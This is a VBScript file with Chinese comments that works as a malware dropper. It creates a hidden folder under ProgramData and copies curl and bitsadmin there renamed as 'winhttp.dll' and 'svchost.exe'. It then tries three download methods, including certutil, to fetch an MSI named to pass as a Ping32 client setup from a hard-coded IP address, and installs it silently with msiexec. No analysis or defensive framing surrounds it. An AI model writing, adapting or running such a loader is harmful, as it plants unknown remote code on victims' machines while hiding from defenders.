Set WshShell = CreateObject("WScript.Shell")
Set FSO = CreateObject("Scripting.FileSystemObject")

Randomize
folderName = Int(9000 * Rnd + 1000)
workDir = "C:\ProgramData\" & folderName & "\"

If Not FSO.FolderExists(workDir) Then
    FSO.CreateFolder(workDir)
    Set objFolder = FSO.GetFolder(workDir)
    objFolder.Attributes = 2
End If

On Error Resume Next
If Not FSO.FileExists(workDir & "winhttp.dll") Then
    FSO.CopyFile "C:\Windows\System32\curl.exe", workDir & "winhttp.dll"
    FSO.CopyFile "C:\Windows\System32\bitsadmin.exe", workDir & "svchost.exe"
End If

' 保留原始文件名下载
originalFileName = "Ping32_Client_Setup_137.220.145.31.msi"
fullPath = workDir & originalFileName

WshShell.Run "cmd /c " & workDir & "winhttp.dll -s -o " & Chr(34) & fullPath & Chr(34) & " http://202.95.1.166:8888/down/CBpjQKIeSKvp", 0, True
WScript.Sleep 3000

WshShell.Run "cmd /c " & workDir & "svchost.exe /transfer windowsupdate /download /priority normal http://202.95.1.166:8888/down/CBpjQKIeSKvp " & Chr(34) & fullPath & Chr(34), 0, True
WScript.Sleep 3000

WshShell.Run "cmd /c certutil -urlcache -split -f http://202.95.1.166:8888/down/CBpjQKIeSKvp " & Chr(34) & fullPath & Chr(34), 0, True
WScript.Sleep 5000

If FSO.FileExists(fullPath) Then
    ' 使用原始文件名安装
    WshShell.Run "msiexec /i " & Chr(34) & fullPath & Chr(34) & " /quiet /norestart", 0, False
    WScript.Sleep 10000
    
    WshShell.Run "cmd /c start /min msiexec /i " & Chr(34) & fullPath & Chr(34), 0, False
End If

WScript.Sleep 30000